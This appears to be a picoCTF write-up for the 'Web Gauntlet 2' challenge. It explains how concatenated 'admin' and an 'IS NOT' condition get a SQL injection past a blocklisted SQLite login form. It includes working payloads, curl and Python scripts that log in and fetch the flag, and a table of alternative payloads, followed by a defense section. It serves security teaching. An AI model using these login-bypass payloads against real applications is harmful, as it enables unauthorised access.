> [!NOTE]
> **CyLab Security Academy / picoCTF writeup.** Flags are redacted. Solve the live challenge for the real value. Only test applications you own or have permission to test.

## Know — Foundations and terminology

**Web Gauntlet 2** is the harder follow-up to Web Gauntlet. It uses the same login form and SQLite backend, but the blocklist is much stricter. It blocks comments, boolean keywords, comparison operators and the word `admin`, and it limits the combined input length to about 35 characters. The bypass uses string concatenation to build `admin` and `IS NOT` for a true condition without using any blocked keyword.

### Key terms

| Term | What it means in plain English |
| --- | --- |
| **`IS NOT`** | A SQL comparison operator. `'a' IS NOT 'b'` is true. |
| **Operator precedence** | Rules that decide which part of a query is evaluated first. `IS NOT` binds before `AND` in SQLite. |
| **String concatenation** | Joining strings with `\|\|`. `'ad'\|\|'min'` equals `admin`. |
| **Blocklist** | A list of blocked strings. Here it includes `or`, `and`, `true`, `false`, `union`, `like`, `=`, `>`, `<`, `;`, `--`, `/*`, `*/` and `admin`. |
| **Combined length limit** | Username plus password must stay under the limit, around 35 characters. |
| **`/filter.php`** | Shows the blocklist and, after login, the flag. |

### Challenge summary

| Field | Value |
| --- | --- |
| Platform | CyLab Security Academy (picoCTF 2021 library) |
| Category | Web Exploitation |
| Difficulty | Medium |
| Bug class | SQL injection filter bypass using `\|\|` and `IS NOT` |
| Backend | SQLite |
| Tools | Browser, Burp Suite, `curl`, `sqlite3` |
| Final payload | User: `ad'\|\|'min` — Pass: `a' IS NOT 'b` |
| Flag format | Redacted `picoCTF{...}` or `academy{...}` |

### How this differs from Web Gauntlet 1

Web Gauntlet 1 allowed block comments. In Web Gauntlet 2, both `--` and `/* */` are blocked. That removes the easy option of commenting out the password condition. You now need a condition that evaluates to true **while staying inside the original query**. The challenge also blocks `=`, so common checks like `1=1` are unavailable.

## Understand — How it works under the hood

The query is still built by string interpolation:

```sql
SELECT username, password FROM users
WHERE username='<user>' AND password='<pass>';
```

The blocklist from `/filter.php` is roughly:

```text
or and true false union like = > < ; -- /* */ admin
```

Because `or` is blocked, the word `password` cannot be typed literally either; it contains `or`. The same applies to `order`. Because `admin` is blocked, the username must be built from pieces.

### Building the admin string

SQLite uses `||` to concatenate strings:

```sql
'ad' || 'min' = 'admin'
```

So the username field becomes:

```text
ad'||'min
```

This closes the quote after `ad`, concatenates `min`, and leaves the trailing quote from the query to close the string. After substitution:

```sql
username='ad'||'min'
```

SQLite evaluates that to `admin` and matches the admin row.

### Making the password condition true without `=`

The second half of the query is:

```sql
AND password='<pass>'
```

We need this condition to be true for any password, without using `=`, `OR`, `AND`, comments, `LIKE` or `>` `<`. SQLite has the `IS NOT` operator. Supply this password:

```text
a' IS NOT 'b
```

The query becomes:

```sql
SELECT username, password FROM users
WHERE username='ad'||'min' AND password='a' IS NOT 'b';
```

In SQLite, equality `=` has higher precedence than `IS NOT`, so the expression is evaluated as:

```text
(password = 'a') IS NOT 'b'
```

`password = 'a'` returns `0` or `1` for each row. `0 IS NOT 'b'` is true. `1 IS NOT 'b'` is also true because the integer and the text `'b'` are different values. So the condition is true regardless of the stored password. Combined with the username match, the query returns the admin row.

### Why the length limit matters

The combined payload is:

```text
ad'||'min   +   a' IS NOT 'b
9 chars         12 chars
```

Total is about 21 characters, below the 35-character limit in Web Gauntlet 2 and even below the 25-character limit in Web Gauntlet 3. Short payloads are a common requirement when filters add length limits. Each character has to do work.

## Practice — Step-by-step walkthrough

> Use only the temporary challenge instance assigned to you. Keep one session across the login and the filter page.

### 1. Read the blocklist

Open the challenge URL and the filter page:

```bash
curl -s http://<challenge-host>:<port>/filter.php
```

Typical output:

```text
Filters: or and true false union like = > < ; -- /* */ admin
```

Read the filter list for your instance. The exact list can differ slightly, but the strategy stays the same.

### 2. Inspect the login request

Open DevTools → **Network**, submit `test` / `test`, and find the POST request. Confirm:

- Request path, usually `/index.php`
- Field names, usually `user` and `pass`
- Method, usually `POST`

The response shows the query or an error message, which helps you verify what your input becomes.

### 3. Enter the payload

Use these exact values:

```text
Username: ad'||'min
Password: a' IS NOT 'b
```

Submit the form. You should see a success message such as "Congrats, you won". The server may show the SQL query it ran, for example:

```sql
SELECT username, password FROM users WHERE username='ad'||'min' AND password='a' IS NOT 'b';
```

### 4. Visit `/filter.php` for the flag

In the **same session**, open `/filter.php`. The page shows the flag:

```bash
curl -s -c /tmp/g2.jar -b /tmp/g2.jar -X POST \
  -d "user=ad'||'min&pass=a' IS NOT 'b" \
  http://<challenge-host>:<port>/index.php

curl -s -b /tmp/g2.jar http://<challenge-host>:<port>/filter.php \
  | grep -oE '(picoCTF|academy)\{[^}]+\}'
```

The flag looks like `picoCTF{...redacted...}` or `academy{...redacted...}`. If the page says you are not logged in, use a browser session or a single `requests.Session()` in Python so cookies persist.

### 5. Python script

```python
import requests

base = "http://<challenge-host>:<port>"
s = requests.Session()

data = {
    "user": "ad'||'min",
    "pass": "a' IS NOT 'b",
}

r = s.post(f"{base}/index.php", data=data)
print(r.status_code, "Congrats" in r.text)

flag_page = s.get(f"{base}/filter.php")
print(flag_page.text)
```

Change the endpoint and field names if your instance's form differs.

### 6. Record the finding

- **Endpoint:** login form.
- **Blocklist:** comments, `or`, `and`, `=`, `like`, `union`, `admin` and more.
- **Bypass:** concatenate `admin` from parts and use `IS NOT` for a true password condition.
- **Root cause:** string-built SQL query protected only by a denylist.
- **Fix:** parameterised queries.

## Master — Advanced edge cases, chaining and defense

### Test in a local SQLite shell

Model the query offline to see why the payload works:

```bash
sqlite3 :memory: <<'SQL'
CREATE TABLE users (username TEXT, password TEXT);
INSERT INTO users VALUES ('admin', 'random-password');

SELECT username, password FROM users
WHERE username='ad'||'min' AND password='a' IS NOT 'b';
SQL
```

The output shows the admin row. Try changing the password condition to see which expressions are true for every row.

### Alternative payloads and ideas

| Idea | Example | Notes |
| --- | --- | --- |
| `GLOB` wildcard | `ad'||'min' GLOB '*'` | SQLite-specific pattern matching. Placement matters; may need to be in the password field. |
| `IS NOT` with strings | Password: `a' IS NOT 'b` | Reliable under the Web Gauntlet 2 filter. |
| `IS NOT` with integers | Password: `0' IS NOT '1` | Similar result but length differs. |
| Under 25 characters | `adm'||'in` + `' | '' IS NOT '` | The variant used for Web Gauntlet 3. |
| SQLite `EXCEPT` | Longer set operation | Works in theory but often exceeds the length limit. |

### How the filter itself can leak information

The response after each login shows the raw SQL query. That is a gift. Read it carefully:

- See where your quotes land.
- See whether the application uses a single query for both fields.
- See whether errors are shown. Error messages reveal the database engine and syntax rules.
- Measure input length limits before crafting payloads.

### Common mistakes

- **Using `admin` directly.** It is blocked. Split it.
- **Using `or` or `and` in the password.** Both are blocked, and `password` contains `or`.
- **Using `--` or `/*` comments.** Both are blocked in this challenge.
- **Using `=`.** The blocklist removes it, so `1=1` fails.
- **Exceeding the length limit.** Count the combined username and password. Spaces count too.
- **Reading `/filter.php` in a new session.** Log in first in the same cookie jar, then fetch the page.
- **Typing smart quotes.** Use plain ASCII single quotes `'`.

### Defense

- Use prepared statements for every query. In SQLite with PHP PDO, bind `:user` and `:pass` instead of interpolating.
- Never rely on blocklists. They are bypassed by concatenation, alternate operators and comment styles.
- Apply server-side input length limits and character allowlists as defence in depth.
- Disable detailed SQL error output in production.
- Store password hashes, not plaintext passwords. A login bypass should not grant admin access without a session check.
- Rate-limit login attempts and monitor for repeated SQL keywords in input.
- Write automated tests with a library of injection payloads and assert that the login fails for all of them.
